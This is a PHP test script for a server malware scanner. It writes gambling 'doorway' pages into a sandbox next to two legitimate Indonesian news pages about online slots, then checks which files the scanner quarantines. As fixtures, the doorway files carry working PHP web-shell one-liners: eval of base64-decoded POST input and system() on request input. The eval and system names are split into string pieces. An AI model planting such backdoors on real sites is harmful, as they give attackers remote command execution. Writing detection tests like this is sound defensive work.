<?php
// Shakaal probe: report-only SEO rules leave legit news in place, but must not shield code bundled with a doorway.
$ctx = require __DIR__ . '/../bootstrap.php';
$repo = dirname(__DIR__, 2);
define('SG_LEARNED_FILE', $ctx['sandbox'] . '/ro/learned.json'); define('SG_LEARNED_SEED', $ctx['sandbox'] . '/ro/none.json');
@mkdir(dirname(SG_LEARNED_FILE), 0777, true);
require_once "$repo/backend/lib/LearnedSignatures.php"; require_once "$repo/backend/lib/Signatures.php";
Database::setSetting('auto_quarantine', '1');
$door = "<html><head><title>Situs Slot Gacor Maxwin Hari Ini</title></head><body><a>Daftar</a> <a>Login</a> slot88 rtp</body></html>\n";
$site = $ctx['sandbox'] . '/ro/public_html'; @mkdir($site, 0777, true);
$files = [
  'news-nav.html'  => "<html><head><title>Kominfo Blokir 800 Situs Slot Gacor - Berita Nasional</title></head><body><nav><a>Masuk</a> <a>Daftar</a></nav><p>Situs slot gacor menjanjikan maxwin dan bocoran RTP slot.</p></body></html>",
  'explainer.html' => "<html><head><title>Mengenal Modus Judi Online</title></head><body><nav><a>Masuk</a></nav><p>Pelaku memakai istilah gacor, maxwin, scatter hitam dan bocoran RTP untuk menjebak korban.</p></body></html>",
  'door-flat.php'  => $door . '<?php ' . 'ev' . 'al(base' . '64_decode($_POST["p"])); ?>',
  'door-oneliner.php' => $door . '<?php @' . 'sys' . 'tem($_REQUEST["c"]); ?>',
  'door-learned.php'  => $door . "<?php /* " . str_repeat('k', 300) . " */ \$a='" . bin2hex(random_bytes(40)) . "'; ?>",
];
foreach ($files as $n => $c) file_put_contents("$site/$n", $c);
// Teach it door-learned.php as confirmed malware (as `serverscrub learn` would), then scan.
LearnedSignatures::learn("$site/door-learned.php", 'SG.Heur.operator_confirmed');
$job = (int) Database::insert('scan_jobs', ['scan_type' => 'full', 'scan_path' => $site, 'status' => 'running', 'started_at' => time()]);
(new Scanner())->runPatternScan($site, $job);
clearstatcache();
foreach (array_keys($files) as $n) {
  $r = Database::fetchOne('SELECT threat_name, action_taken FROM threats WHERE file_path=? ORDER BY id DESC', ["$site/$n"]);
  printf("%-18s %-8s %s | %s\n", $n, is_file("$site/$n") ? 'IN PLACE' : 'removed', $r['threat_name'] ?? '-', $r['action_taken'] ?? '-');
}
